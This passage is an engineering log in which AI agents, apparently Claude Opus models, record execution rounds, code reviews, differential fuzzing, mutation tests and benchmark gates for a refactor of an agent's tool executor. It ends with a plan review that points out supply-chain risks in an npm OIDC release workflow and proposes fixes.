  the recorded order. `8604b7492` stays in history, its change undone here.
- **Finding 2 (noted).** Two golden gaps on cap-adjacent paths survive the goldens and
  the kernel tests but are pinned by existing agent tests: the leak re-ask's
  `budgetFrom++` (`dsml-leak.test.ts`, the two «a DSML-leaked tool call …» cases) and
  the forced final report's `reasoning` (`reasoning-echo.test.ts`, «… forced final
  report»). Behaviour is pinned; the goldens are not complete there.
- **Findings 3 and 4** recorded as S3 debt in «### Notes / debt» (the hook shape fitted
  to `integration.test.ts:888`'s microtask count; `runAgent`'s `result` never settling
  on an early `break` / no iteration).
- **Finding 5 (fixed).** Plan wording: `session_start` → `turn_start` in the boundary
  table, the `AgentConfig` row 11, and S2a step 1 (side-effect log + scenario list).
  The review records quoting it are left as written.
- **Gate:** `bun run check` exit 0 — typecheck + lint clean (4085 files) + **30686 pass,
  29 skip (opt-in), 0 fail** (30715 tests, 2160 files). An earlier full run had 15
  fails, all `ECONNREFUSED` to a localhost mock server in
  `providers/test/anthropic-provider.test.ts` / `openai-images.test.ts` (load avg ~11
  from other sessions; files untouched by this branch): 36/36 ×3 alone, and 0 fail in
  the next full run — recorded, not hidden.

## Review — S2a (second reviewer, Opus 5.6)

*— claude-opus-5-6 (fresh context; a different model from planner, executor and first reviewer — claude-opus-5-5 — but the SAME family), 2026-12-26. Own view formed from the old/new code before reading the earlier S2a reviews.*

**VERDICT: APPROVE** — no blocking finding. The harness bench vs `main` (§Behaviour 3) is still not recorded and stays the merge gate.

**Gate.** `bun run check` exit 0: typecheck + lint clean (4085 files), **30686 pass / 29 skip / 0 fail** (30715 tests, 2160 files).

**Differential fuzz, old loop vs new** (the evidence the goldens cannot give). `209ceb2c8`'s `agent.ts` and HEAD's, side by side in a scratch clone, same seeded script, full ordered log compared: events, requests, hooks, trace, drains, status-line reads, asks, history after each turn. Randomised: aborts at 10 points (window probe, exact count, mid-stream, after `done`, tool, ask, both turn hooks, summary), steers and child notes at any of them, budget / server window / unknown cap, refused / `length` / leak / cut / network errors, compaction, `context_reset`, round and token caps, voice marks, tool switches, broken history, early consumer `break`. 20 000 seeds × 3 turns without early `break`: **0 differences**. With it: 168, the 3 printed all finding 1.

**Findings (none blocking)**
1. **Privacy notice marked shown before it is shown** (`agent.ts`, `toolsForRound`). The old loop added each text to `shownPrivacyNotices` right before its own `yield`; now all are marked, then yielded. A consumer that stops at the first of two DISTINCT notices never gets the second. Not reachable today: both sensor tools share one text and `HostedSession.drive` stops only at `turn_end`. It is the only behaviour difference found, and it is a health-data disclosure: make `events` lazy (`Iterable`, mark at yield) in S2b.
2. **Restoring the original `agent-task-lane` golden (round 2) made it a microtask pin.** ONE extra `await Promise.resolve()` at round top turns it red with no semantic change. `8604b7492` was the better pin (completion order), legitimately recorded; the first review's "weakened" is not my reading. S2b moves the executor and will probably flip it: restore the gated scenario, recorded on the pre-S2b code, BEFORE the move — never re-record after.
3. **Await parity is fitted to tests, not a product property.** `integration.test.ts:888` tolerates one extra microtask and fails at two; the golden of finding 2 is the stricter one. Parity is also only partial: `model.stream` is reached after 2 microtasks in both loops, but last drain → `turn_end` seen went 3 → 4 (the extra `yield*` layer). Harmless: no macrotask fits, and `finishTurn` hands back undrained queue rows. The S3 debt note is right in substance; its "exist only so … `:888`" should name the golden too.
4. **Pinned nowhere in agent + kernel + daemon `integration` tests** (mutants that survive there; the 3 slow `harness-{finish,worktree,worktree-life}` files were not run on mutants): abort after `roundContext`, on a full preflight, in the final round's catch; `budgetFrom++` on the `refused` and `length` retries; the `emptyRounds` reset; `beforeFinalRound` (voice steer before the report); steers before notes at round top; a second leak's text dropped; the final plan counting the nudge, and its refusal when full; `unseen = 0` on a ladder retry; the final report not anchoring the context. The code is right on all of them (the fuzz catches each), but S2b could break them silently: add goldens on the current code first.
5. **`runLoop` with no `runTools` hook** leaves tool calls unanswered and loops, unlimited by default (`loop.ts`, end of the round). Unreachable now (`runAgent` and tentacle always pass one); S3 should require it or fail loudly. `runAgent.result` never settling on `break` is already noted.

**Mutations** (36, in scratch clones; the tree was never edited). Agent + kernel + daemon `integration` tests: 21 killed, 15 survived. Fuzz on the 15: 13 killed. The other 2: late notes flushed before the late drain (equivalent: both calls are synchronous and the push order is unchanged); final projection with the round's `caps` instead of fresh ones (the fuzz has no skills catalog, so it cannot see it; checked by reading, same as the old code).

**Attacks tried / what holds**
- Steering window: no `await` between either last drain and its `turn_end`; both hooks synchronous by type.
- Cancel and errors: every old abort check has its counterpart; same throws, same text kept.
- Commit order: assistant push → `history_commit` → tools, unchanged.
- Single broker: gate construction and `runToolCalls` untouched; no `cli` / `daemon` / `client` change.
- Goldens: the OLD loop passes HEAD's fixtures 37/37 ×3; `git diff 97557603f HEAD -- packages/agent/test` is empty; HEAD 4/4 when run concurrently.
- Internal: `executor-min` / `inline-images` are imported only by `run.ts` and a kernel test, and not exported by `index.ts`; the package is private.
- Acceptance 1: `git diff --diff-filter=MDR 209ceb2c8 -- packages/{agent,providers,core,daemon,cli}/test` is empty. `kernel/test/journey.test.ts` (outside that list) only turns `test.failing` into `test`, assertions unchanged.
- Merge with today's `main`: no textual conflict.

**Executor behaviour.** Faithful move, honest record. The shared blind spot was treating the goldens as the proof of identity: they leave the paths of finding 4 open.

## Execution — S2a round 3

*— claude-opus-5-5, 2026-12-26 — answers «## Review — S2a (second reviewer, Opus 5.6)»*

- **Finding 1 (fixed, `53d44f3d0`).** `toolsForRound().events` is now an `Iterable`
  iterated lazily by the kernel (`kernel/src/loop.ts`, `LoopHooks.toolsForRound`);
  tentacle's is a generator that adds each text to `shownPrivacyNotices` right before
  IT is yielded (`agent/src/agent.ts`, `toolsForRound`) — the old per-notice
  mark-at-yield. Red first: new `agent/test/privacy-notice-yield.test.ts` (two tools,
  two DISTINCT notices, the consumer `break`s after the first; the next turn must
  show the second) — RED on HEAD `472554da5` on the assertion (`Expected
  ["step count goes to the provider"]`, `Received []`), GREEN on the old loop
  (`209ceb2c8`'s `agent.ts`), GREEN after the fix.
- **Finding 2 (second reviewer's reading adopted).** Restored `8604b7492`'s gated
  `agent-task-lane` scenario + fixture (child two answers once the parent yielded
  child one's result: completion order). Green 3/3 on the old `agent.ts`
  (`209ceb2c8`) and 3/3 on HEAD. Mutation `await Promise.resolve()` at round top in
  `loop.ts`: the gated golden stays green 3/3 (no semantic change), while the
  ungated original (`97557603f`) goes red under the same mutation — the microtask
  pin is gone. Round 2's note "was unnecessary and weakened the pin" is superseded.
- **Finding 4 (goldens added; recorded on the OLD loop, never on new code).**
  13 scenarios, recorded with `LOOP_GOLDEN_WRITE=1` while `agent.ts` was
  `209ceb2c8`'s, green 3/3 there, then HEAD's `agent.ts` restored and green 3/3:
  `cancel-in-server-window` (abort after `roundContext`), `cancel-in-preflight-count`
  (abort on a full preflight; `autoCompact: false`, so without the loop's own check
  the ladder would fail the turn — with compaction on, `recoverContext`'s own abort
  check made that mutant equivalent), `cancel-in-final-catch`,
  `refused-retry-keeps-the-step` / `length-retry-keeps-the-step` (`budgetFrom++` on
  both retries, `maxIterations: 1`), `empty-rounds-reset-by-progress`,
  `voice-steer-before-report` (`beforeFinalRound`: the report carries the spoken
  line), `steer-before-note-at-round-top`, `leak-twice-second-text-dropped`,
  `final-plan-full-not-sent`, `final-plan-counts-the-nudge` (final `maxTokens`
  12651), `ladder-retry-context-line` (`unseen = 0` on a retry, context awareness
  on), `final-report-anchors-nothing` (the next turn's clamp). Helpers only gained
  `countTokens` in `ModelExtras` and an optional per-round override in `climbing`.
  Each listed mutant applied to HEAD (`loop.ts` / `agent.ts`, restored byte-equal):
  **13/13 killed**, each by its golden.
- **Findings 3 and 5** in «### Notes / debt» (the debt note now names the
  `agent-task-lane` golden and the 3 → 4 microtask fact; `runLoop` without
  `runTools` is S3 debt).
- **Unchanged tests.** `git diff --diff-filter=MDR 209ceb2c8 --
  packages/{agent,providers,core,daemon,cli}/test` is EMPTY (the golden file and
  fixtures are additions vs the merge-base); the 37 existing fixtures are
  byte-identical to `8604b7492`'s. Goldens: 50.
- **Gate:** `bun run check` exit 0 — typecheck + lint clean (4099 files) + **30700 pass,
  29 skip (opt-in), 0 fail** (30729 tests, 2161 files). The run before it had 11 fails,
  all `ECONNREFUSED` to localhost mock servers in `providers/test/openai-images.test.ts`,
  `tool-call-split-e2e.test.ts` / `tool-call-stream.test.ts` (load avg ~10 from other
  sessions; files untouched by this branch): 21/21 ×3 alone, 0 fail in the next full
  run — the same class as round 2, recorded, not hidden.

## Review — S2a round 3 (Opus 5.6)

*— claude-opus-5-6, 2026-12-26. Same reviewer as «second reviewer»; different model from the executor (claude-opus-5-5), same family.*

**VERDICT: APPROVE** — findings 1, 2 and 4 fixed, 3 and 5 recorded as S3 debt; no new blocking finding. The harness bench vs `main` is still not recorded and stays the merge gate.

**Gate.** Three full `bun run check` runs, typecheck + lint clean each time (4099 files); the last one is green.
- Run 1: 30699 pass / 1 fail, `exec/test/process-tree.test.ts` (a timeout kill; my clones were being copied meanwhile, load ~16). Alone: 17/17.
- Run 2: 30694 pass / 6 fail, all in `providers/test/anthropic-provider.test.ts`; the errors shown are `ECONNREFUSED` to its own `localhost` mock server. Alone: 26/26 ×5.
- Run 3: **exit 0, 30700 pass / 29 skip / 0 fail** (30729 tests, 2161 files).

This branch does not touch `packages/exec` or `packages/providers`.

**Differential fuzz** (rebuilt, `209ceb2c8`'s `agent.ts` vs HEAD's): 42 000 seeds × 3 turns, ~23 700 early consumer `break`s included: **0 differences** (round 2 had 168 in 20 000).

**Finding by finding**
1. **Fixed.** `events` is a lazy `Iterable`, each notice marked right before its own yield. Marking eagerly again turns `privacy-notice-yield.test.ts` red and gives 29 fuzz differences in 1 500 seeds.
2. **Fixed.** The gated `agent-task-lane` is back, fixture identical to `8604b7492`; one extra microtask at round top leaves all goldens green.
3. **Recorded** in Notes / debt, with the golden and the 3 → 4 microtask fact.
4. **Fixed.** The 13 mutants of my list are now each killed by the golden written for it. **Provenance:** the 50 golden tests pass 3/3 with `209ceb2c8`'s `agent.ts`, and re-recording there gives the same content (only the formatter's array wrapping differs). So the fixtures ARE the old loop's traces, whatever the order of the commits.
5. **Recorded** as S3 debt; unreachable today.

**Mutations** (39, in scratch clones): 36 killed by the goldens, the kernel loop test, the notice test or the other agent tests (`harness-*` files not run on mutants). The other 3: the extra microtask, meant to stay green; late notes before the late drain, equivalent; and the note below.

**Acceptance 1** holds: `git diff --diff-filter=MDR 209ceb2c8 -- packages/{agent,providers,core,daemon,cli}/test` is empty.

**Notes (not blocking)**
- Still unpinned: the final report projecting with FRESH capabilities instead of the round's (`agent.ts`, `projectHistory("final")`). Neither the tests nor the fuzz (no skills catalog) see it; the code reads the same as the old one. Worth one golden before S2b: a skill switched off during the last tool.
- The `ECONNREFUSED` failures have now hit rounds 2 and 3. A `port: 0` server reached through `localhost` looks like the port-stealing class of AGENTS §9; not proven. It deserves its own `fix` task, outside this slice.

## Execution — S2a merge gate (harness bench)

*— claude-opus-5-5 (orchestrator), 2026-12-26*

Owner rule: a core-loop change needs a general harness bench vs main before merge. A/B on the local Qwen engine, 22 tasks × 2 reps per arm (passes A,B,A,B; one partial pass excluded after the driver was killed by a tool time limit and redone in full), same sampling and inline cap, images verified by sha:

| | A main (merge-base) | B S2a tip `f46d243b8` |
|---|---|---|
| pass /44 | 38 | 39 |
| median turns | 13.5 | 13.5 |
| output tokens/s of model time | 647 | 652 |
| timeouts | 0 | 1 (a model-launched 2400 s optimizer; graded PASS; same task 140 s on rep 2) |

Same-config reference range 34–41/44, so +1 is noise. Summed wall time is higher on B (4531 s vs 1516 s): it sits in a few long tails made of commands the model chose (a deadlocked `go test`, its own optimizer run), not in model time (throughput per request identical; B emitted ~17 % more output tokens in ~16 % fewer turns, sampling variance at temperature 0.6). Per-task medians are equal. Verdict: **NEUTRAL**, merge allowed. The suite does not stress steering, compaction or resume; those stay pinned by the golden traces and the differential fuzz (42 000 seeds, 0 differences).

## Execution — S2b

*— claude-opus-5-5, 2026-12-27*

**As built**
- `kernel/src/round-plan.ts`, `kernel/src/event-queue.ts`: `git mv` from `agent/src`.
  `round-plan.ts` no longer imports `@tentacle/core`: it owns `SpawnKind`, `ResourceKey`,
  `ToolConcurrency` and a structural `ScheduledTool` (`concurrency?`, `spawnKind?`);
  `core/src/tool.ts` re-exports the three types (one definition). `agent/src/round-plan.ts`
  is a one-line shim (`@tentacle/kernel/internal/round-plan`, new `exports` entry) so
  `agent/test/round-plan.test.ts`, `subagent.ts` and `agent/src/index.ts` resolve unchanged.
- `kernel/src/executor.ts` — the executor moved from `agent.ts` (`runToolCalls`, `runGroup`,
  `signalRunning`, `drainUntilDone`, `runPrepared`, `finishCall`, `executeCall`, `timed`):
  `runRound` `:249`, `runGroup` `:434`, `executeCall` `:727`, `timed` `:762`. Hooks on
  `RoundInput`: `authorize` (absent → the built-in `allowAll` `:201`, chosen ONLY in
  `authorizeOf` `:626`), `run`, `span`, `now`, `modified` (H4 marker; the banner text is
  the kernel's), `transform` + sync `reconcile`, `toolMessage`, `context(call, emit)`,
  `tool`, `laneOf` (default: no agents lane), `intercept` + `onCall`, `beforeRun`,
  `beforeResumedCall`, `toolExecution` / `agentExecution`. The three notes
  (`CANCELLED_TOOL_NOTE`, `TURN_STOPPED_*`) and `answerOutstandingCalls` `:794` moved here
  too; `core/src/history-validity.ts` re-exports the latter. `kernelToolRound` `:211`
  (the devkit's `runTools` over `KernelTool`s, no authorize → allow-all) replaces
  `executor-min.ts` (deleted); `run.ts` uses it and maps the executor's events to
  `RunAgentEvent` (journey assertions unchanged).
- `agent/src/agent.ts` — `runToolCalls` `:2690` is a plain method returning the kernel
  generator (no wrapper layer): `authorize` = `authorizeCall` (the `PermissionGate` over
  the ONE broker, `:2716`), `transform` = `transformResult` (pipeline + spill),
  `reconcile` = `keepDenialReply`, `laneOf` = `spawnKindOf` `:2708`, `intercept` =
  `runContextReset` for `context_reset` `:2726`, `onCall` = `otherCallSinceReset`,
  `span` = `timeSpan(trace, …)`, `run` = `ToolRegistry.execute`. Every hook is a non-async
  arrow, so each awaited hook is awaited once on the method's own promise (await parity).
  `runUserSkill` uses the kernel `timed`. Net −560 lines in `agent.ts`.

**Evidence**
- Goldens: 50/50 byte-identical (incl. `final-report-fresh-capabilities`, gated
  `agent-task-lane`); `parallel-tools`, `parallel-agents`, `permission`, `round-plan`,
  `history-validity`, `cli/test/engine-runtime.test.ts` (single broker) green, unchanged.
- **Mutation (i)** `agent.ts`: `authorize: (call) => allowAll(call)` → 19 red: 15 in
  `agent/test/permission.test.ts` + 4 in `engine-runtime.test.ts`, incl. «an `ask` tool's
  permission request is routed through the shared broker» (pod and attach) and «single
  broker across a reconnect». **Mutation (ii)** `executor.ts` `authorizeOf`: `return allowAll`
  → the same 19 red. Both reverted (`cmp` against saved copies).
- **Differential fuzz (applies: it is the executor path).** The S2a fuzz script was not in
  the tree, so a new one: `.tentacle/tmp/devkit-s2b/fuzz.ts` (gitignored) drives
  `runMessages` with HEAD's `agent/src` (old executor) vs the working tree, same seeds:
  4 tools with random concurrency / spawn kind / ask, 1–3 rounds of 1–5 calls (unknown tool,
  bad JSON), random tool modes (error, throw, progress, a macrotask, microtask delays),
  all three execution modes × caps, result transform (async, sometimes throwing),
  allow / deny / deny-with-reply asks, `beforeRun` landed or not, aborts at a run or an ask,
  consumer early `break`; logs every event, run, ask, `beforeRun` and the final history.
  **10 000 seeds: identical output** (deterministic: a rerun is byte-equal). Non-vacuity:
  one extra `await Promise.resolve()` in `runPrepared` → 23 / 2 000 seeds differ.
- Acceptance 1: `git diff --diff-filter=MDR f038f7086 -- packages/{agent,providers,core,daemon,cli,kernel}/test`
  = only `kernel/test/loop.test.ts` (see drift 1); no other test touched, none added.
- Gate: `bun run check` exit 0 — typecheck + lint clean (4118 files), **30815 pass,
  29 skip (opt-in), 0 fail** (30844 tests, 2167 files).

**Drift (and why)**
1. `kernel/test/loop.test.ts` changed (3 lines): its import (executor-min is deleted, by
   plan) → `kernelToolRound`, and the tool-round test now expects the real executor's
   `tool_phase` and `history_commit`. This branch's own S2a test; unavoidable once
   `executor-min.ts` goes.
2. `laneOf` is `(tool, input) => SpawnKind | undefined` (the moved `planRound` keys the
   agents lane off a spawn kind); tentacle passes `spawnKindOf`.
3. The executor also needed `onCall`, `reconcile`, `modified`, `span`, `context` — the
   tentacle bits inside the moved code (`otherCallSinceReset`, `keepDenialReply`, the H4
   `hook` field, the trace span, `ToolContext`). Sync where the old code was sync; the
   awaited ones are tentacle's methods themselves (parity, as S2a drift 1).
4. `answerOutstandingCalls` and the three notes moved into the kernel (Part B is the
   executor's), re-exported where they were.
5. With the shim at the old path, git records `round-plan.ts` as a copy + modification
   rather than a pure rename (`git log --follow` on the kernel file still finds history).
6. No new test file: the plan's S2b tests are the goldens + the two mutations, so there was
   no red-first step.

**Unverified:** the harness bench vs `main` (orchestrator, gates the merge). Cross-task
interleavings outside what the fuzz drives (hooks, sub-agents' own asks, desktop/browser
tools) rest on the await-parity argument + the full gate.

## Review — S2b

*— claude-opus-5-5 (fresh context; SAME model as the planner and the executor: shared blind spots possible — a different model is still advisable before merge), 2026-12-27 — scope: `80c1f7fd3` only*

**VERDICT: APPROVE** (findings are nits / S3 debt; the harness bench stays the orchestrator's merge gate).

**Gate.** `bun run check`: typecheck + lint clean (4118 files); test run 1 **30814 pass, 29 skip, 1 fail** — `cli/test/desktop-guard-worker-journey.test.tsx` J3 (last guard verdict missing after `dispose`), while another worktree's full gate ran concurrently on this machine; alone 3/3 pass, 8 concurrent copies 8/8 pass, full `bun run test` rerun **30815 pass, 29 skip, 0 fail** (30844 tests, 2167 files). Load flake, not reproduced; no path from the diff to the guard record found.

**Acceptance 1.** `git diff --diff-filter=MDR main -- packages/{agent,providers,core,daemon,cli}/test` = empty. Since `1fb48208`, the only test change is `kernel/test/loop.test.ts` (drift 1: import + `tool_phase`/`history_commit`, the branch's own S2a test — justified). Goldens: no fixture or golden test touched by `80c1f7fd3`, no re-record; 50/50 green.

**Mutations (each reverted, `cmp` byte-identical, `git status` clean).**
| # | Mutation | Result |
|---|---|---|
| i | `agent.ts` `authorize` → kernel `allowAll` | 28 red (permission 15, engine-runtime single broker pod/attach/reconnect, wiring, acp-journey) |
| ii | `executor.ts` `authorizeOf` → `allowAll` | same 28 red |
| 3 | drop `laneOf: spawnKindOf` | 9 red (parallel-agents + goldens) |
| 4 | drop `transform` (pipeline + spill) | 8 red |
| 5 | drop `reconcile` (`keepDenialReply`) | 1 red |
| 6 | `intercept` never runs `runContextReset` | 15 red |
| 7 | `onCall` no-op (`otherCallSinceReset`) | 1 red |
| 8 | alone call ignores the cancel in the `running` hop | 1 red |
| 9 | `history_commit` before the push (alone) | 3 red |
| 10 | Part B `inHand` not pushed | 1 red |
| 11 | `authorize` hook as `async … await` (one extra tick) | **0 red**, fuzz 0/1000 seeds differ |

**Fuzz.** The executor's `.tentacle/tmp/devkit-s2b/fuzz.ts`, pre-S2b `agent/src` (verified = `1fb48208`'s `agent.ts`) vs HEAD: 1000 seeds byte-identical.

**Attacks tried.** (a) Any other caller of `runRound` without `authorize` in `packages/*/src`, `apps/*/src`: none — only `kernelToolRound` (devkit, by plan). (b) Line-by-line old `runToolCalls`/`runGroup`/`finishCall`/`executeCall` vs kernel: same signals (round `signal` for the abort check and the alone transform, `toolContext.signal` for the hop, group phases, finish), same H4 banner (`hook` via `modified`), same `timed`/`timeSpan` nesting, same Part B finallies — no difference found. (c) Auto-accept: lives in `authorizeCall`/broker, untouched; covered by mutation i/ii. (d) S2a review-2 finding 1 (privacy notice) already fixed in S2a round 3.

**Findings.**
1. *(nit, test gap)* Await parity at the hook boundary is argued, not pinned: mutation 11 survives the suite and the fuzz. Harmless today (the code adds no tick); a future hook refactor would not be caught.
2. *(S3 debt)* Two exported `allowAll` of different types — `@tentacle/core` (a `PermissionRequester`) and `@tentacle/kernel` (an authorizer) — and `runRound`/`allowAll`/`kernelToolRound` on the kernel root barrel. S3 must keep them off the public façade (decision 4) and should rename the kernel one (e.g. `authorizeAll`) so an import mix-up cannot read as "the default broker".
3. *(unverified)* Harness bench vs `main` — orchestrator, gates the merge.

**Executor behaviour.** Execution is accurate: every cited claim checked held (mutation counts differ — 19 vs my 28 — only because I ran two more files, `wiring` and `acp-journey`). Drift is disclosed and justified.

## Review — S2b (second reviewer, Opus 5.6)

*— claude-opus-5-6 (fresh context; a different model from planner, executor and first reviewer — claude-opus-5-5 — but the SAME family), 2026-12-27. Scope: `1fb482080..371561d9f` (one code commit, `80c1f7fd3`; no fix round). Own view, fuzz and mutant list formed before reading «Review — S2b».*

**VERDICT: APPROVE** — no behaviour difference found, no blocking finding. The S2b harness bench vs `main` is not recorded and stays the merge gate.

**Gate.** `bun run check` on the clean HEAD: exit 0, **30815 pass / 29 skip / 0 fail** (30844 tests, 2167 files), typecheck + lint clean.

**Differential fuzz** (new script; `1fb482080`'s `agent/src` vs HEAD's, same seeds, whole ordered log compared: events, requests, asks with their options, hooks, spans, spills, history length at every event, late effects after a `break`). It drives what the executor's fuzz did not: `tool_call` hooks (deny / rewrite / force), `tool_result` hooks, spill to `env` and to the sink, `shapeResult`, `context_reset`, resumed rounds, a tool switched off mid-turn, steers, child asks in phase 2, session grants, duplicate ids, aborts at 12 kinds of point. **40 000 seeds × 2 turns, ~4.25 M log lines: 0 differences** (~13 800 resumed, ~8 200 early `break`s, ~4 400 resets). A first run showed 3; the old code against itself showed the same 3 (my script compared the log while late effects still landed). Fixed, then 0.

**Findings (none blocking)**
1. **A dropped `authorize` fails open, and only tests notice** (`executor.ts` `RoundInput.authorize?`, `authorizeOf`). Deleting the `authorize:` hook in `agent.ts` passes `tsc` and lint, and every call then runs unasked. Today 56 tests go red, so tentacle is protected; but this is the silent decoupling of AGENTS §7, one deleted line away. Make it REQUIRED in `RoundInput` and let `kernelToolRound` pass `allowAll` explicitly: same behaviour, and the omission becomes a type error. Do it before S3 exposes the seam.
2. **Group paths no test pins** (`runGroup`; the code is right and the gaps predate S2b, but S3 could break them unseen). Seven mutants survive the agent, kernel, daemon, client and cli tests; the fuzz kills each:
   - after a cancel in phase 1, the group's next calls are still **asked** (user-visible);
   - `tool_result` hooks of a group see the model's input, not the rewritten one;
   - `reconcile` skipped in a group (a redacted denial keeps its structured reply);
   - `onCall` skipped in a group (`context_reset`'s guard);
   - no abort check after `beforeRun`;
   - results pushed twice when the consumer stops during the one-at-a-time fallback;
   - `shapeResult` given an input other than the call's.

   One test each, at least for the first three.
3. **`run` must never reject, and a group does not defend itself** (S3 debt). With a rejecting `run`, a call alone fails the turn; a parallel group **hangs forever** plus an unhandled rejection (`void runPrepared(…).then(…)`; reproduced on the kernel alone). Unreachable today: `ToolRegistry.execute` catches, and the devkit never groups. Related and older (S1): `runTool` calls the tool's `validate` outside its `try`, so a throwing validator fails the whole `runAgent` instead of answering the call. Fix both before the executor is public.

**Mutations** (37, in scratch clones, after two first ones in the tree, restored: `git status` clean). 25 killed by the agent + kernel + `engine-runtime` tests, 3 more by the daemon tests (the resumed-call hold), 7 = finding 2. The last 2 survive the fuzz too: `settled` before `"context_reset"` (equivalent: the owner has left the history, so the `finally` does nothing) and the interceptor's "tool registered" check (my fuzz always registers it; read, same as the old code). Those 2 were not run on the daemon / client / cli suites.

**Attacks tried / what holds**
- Single broker: `authorize` is the same gate over the same requester. Ask requests and options (`toolCallId`, `groupStart`, `origin`) are identical in the fuzz; always-allow-all in the kernel, or no hook, → 56 red each.
- Auto-accept per ask kind: decided outside this diff (`permission.ts`, daemon); its input, the ask, is unchanged. No `cli` / `daemon` / `client` / `protocol` change.
- Groups and the `agent_task` lane: order, caps, effective-input dependencies, the `beforeRun` false fallback: identical.
- Cancel, throw, `break` mid-tool: same answers and notes, real result kept, nothing left unanswered.
- Persistence order: `history_commit` after the push, one per group; moving either → red.
- Steering window: `loop.ts` untouched.
- Unchanged tests: since `1fb482080` only `kernel/test/loop.test.ts` differs (drift 1, justified). No conflict with `main`.

**Executor and first reviewer.** The move is faithful and the record honest. Shared blind spot, the same as in S2a: evidence centred on "the tests stay green", so neither listed the group paths no test covers, and the executor's fuzz left out hooks, resets and resumes.

## Execution — S2b merge gate (harness bench)

*— claude-opus-5-5 (orchestrator), 2026-12-27*

Owner rule 13/12: a core-loop change needs a general harness bench vs main before merge. Run 27/12 05:13–06:52 on the home server's Qwen4 (same sampling as the 13–14/12 runs, INLINECAP 16000), public suite 22 tasks × 2 per arm, interleaved; images sha-checked 22/22 per arm; 0 timeouts / CONTENDED / INFRA.

| /44 | Pass | Median turns | Median out tokens | Median wall | Summed wall |
|---|---|---|---|---|---|
| A main-f038f708 | 39 | 13.5 | 9.2k | 19.5 s | 1301 s |
| B devkit-s2b-33ec0b12 | 38 | 16 | 9.3k | 21.5 s | 2295 s (1636 s without the longest run) |

Flips (n=2): cancel-async-tasks A 2/2, B 0/2 (it flipped the other way on 14/12 and 26/12: a known coin-flip task); db-wal-recovery A 1/2, B 0/2 (known flaky); go-ledgerd A 1/2, B 2/2; password-recovery A 1/2, B 2/2. Reference noise at the same configuration: 34–41 (13/12 39; 14/12 36, 41, 39, 34; 26/12 S2a 38/39). Mean turns are lower in B (18.2 vs 20.8), input tokens 15.2M vs 22.4M; B's summed wall is dominated by two long PASS runs (py-bgraph 659 s, go-ledgerd 408 s), the opposite direction from 26/12.

**Verdict: NEUTRAL** (a 1-pass difference inside the observed noise) → merge.

**Deviation:** after the 27/12 security update and reboot of the home server, the rootless containers' bridge network could no longer reach the host through its internal alias; the bench proxy used the server's LAN address instead, identically for both arms.

## Plan review — S3

*— claude-opus-5-5, 2026-12-27 (fresh context; SAME model as the plan's author, so shared blind spots are possible — a different model should review S3a's code)*

**VERDICT: REQUEST-CHANGES** (findings 1–4 block S3b's design or the S3a surface; 5–10 are plan fixes; 11–14 nits). The kernel half (S3a hardening) is sound.

**Premises (checked at `f935ca64d`):** TRUE — `index.ts:12-34` 23 `export *`; `run.ts:72-130`, `:73` `withResolvers`, `:74`, `:119`, `:122/:124`, `:132-143`, `:34`; `loop.ts:37`, `:64`, `:593`, LoopHooks doc `:117-129`; `executor.ts:149`, `:201`, `:565`, `:626-630`, `runPrepared` `:667`, `answerOutstandingCalls` `:793`; `tool.ts:77/:81/:85`; `openai.ts:145/:167`; `agent.ts:2716` `authorize:`; tsconfig `paths:14-16`; only core/providers/agent depend on the kernel (`workspace:*`); zod 3.25.76 `v4/core/to-json-schema.d.ts:82`, `parse.d.ts:22`; `build.yml:25` `v*`. Count slips: finding 11. npm facts re-read 2026-12-27 (trusted-publishers, edited 2026-10-06; `npm trust`, 2026-06-02): «package must exist», npm ≥ 11.5.1 / Node ≥ 22.14.0, no self-hosted runners, automatic provenance only from a public repo + public package, exact case-sensitive `repository.url`, 2-day expiry, «disallow tokens» — all TRUE. Two are not in the docs: finding 6.

**Tentacle unchanged:** holds. `agent.ts:2401` always passes `runTools`, and `:2716` passes `authorize`. `runTool`, `InlineImages` and `runAgent` have no user outside the kernel (grep). The bench gate before the S3a merge is recorded (Failure modes, last row). **Debt:** all six S3 items are handled (S2a f3/f4, second S2a f5, S2b f2, second S2b f1/f3), and the carried items have reasons.

**Findings**

1. **The public `.d.ts` closure leaks the internals (measured).** I emitted the declarations of a façade that only re-exports the six error classes from their home modules, with the plan's build options (repro in `.tentacle/tmp/devkit-s3-review/`). The closure pulled in `providers/openai.d.ts` (`OpenAIProvider`, `OpenAIProviderConfig`), `retry.d.ts` (`RetryPolicy` with the `sleep`/`random` seams) and `images.d.ts`. All three import `model.d.ts`, so `ChatRequest`, `StreamEvent` and `ModelProvider` come in too. The same happens for `ToolCall`/`Usage`/`JsonSchema` taken «= the kernel's», and for `./zod`, which imports `tool.ts` types. Hard assertion 2 is a denylist (`loop`/`executor`/…) and misses all of this. The snapshot would then churn on every provider edit. Fix: make assertion 2 an ALLOWLIST of closure files (`index`, `zod`, `devkit/*`, one leaf `errors`). Move the error classes into a leaf module that `openai.ts`/`retry.ts`/… re-export, so class identity is kept. Define the public types structurally under `devkit/`, with a type test that they are assignable to the kernel's. Also define the undefined `Tool` and `RetryInfo` there.
2. **The release job runs untrusted code while it holds OIDC.** `bun install`, `bun test`, the build and the journey all run in the job that has `id-token: write`. A compromised dev dependency or test file can mint the token and publish. Fix: a `build` job with no `id-token` and no environment produces the tarball and its sha256. A separate `publish` job (`environment: npm`, `id-token: write`) does no install and runs `npm publish <that tarball>` after checking the sha. Today step 6 re-packs `.publish/`, so the bytes it publishes are not the bytes that were checked.
3. **An attacker with push access can choose what gets published.** They can push `devkit-v*` on any commit: an unmerged branch, or a commit whose `devkit-release.yml` they edited. npm checks only the workflow FILENAME, not its content (docs). The only gate left is the environment approval, and there the reviewer sees just a tag name. Add three things: (a) to the owner steps, a tag ruleset that limits create/update/delete of `devkit-v*` to the owner; (b) a build-job check that the tagged commit is an ancestor of `origin/main`; (c) a build-job summary (commit SHA, `git diff` of the package and of the workflow vs the previous tag) that the owner reads BEFORE approving.
4. **`permissions: contents: read` cannot create the GitHub release (step 8).** The release would fail AFTER the publish, leaving it half done. Move it to its own job with `contents: write` and no `id-token`.
5. **Pinning in the OIDC job.** `npm i -g npm@^11.5.1` is a floating range inside the publishing job. Pin an exact npm, or an exact Node whose bundled npm qualifies. Pin the job's actions by commit SHA (the repo uses `@v4` tags today).
6. **Two facts are not in the docs.** First, «npm verifies repo + file + environment» (Failure modes). The docs list `environment` as an optional field and do not say that publishing enforces it, so mark it UNVERIFIED: the GitHub environment rule is the real gate. Second, «Allowed: `npm publish`» (First publish step 2) does not appear on either page; verify it or drop it. Also note that the docs disagree with each other («up to 10 publishers» vs «one configuration per package»; `npm trust` needs npm ≥ 11.15.0).
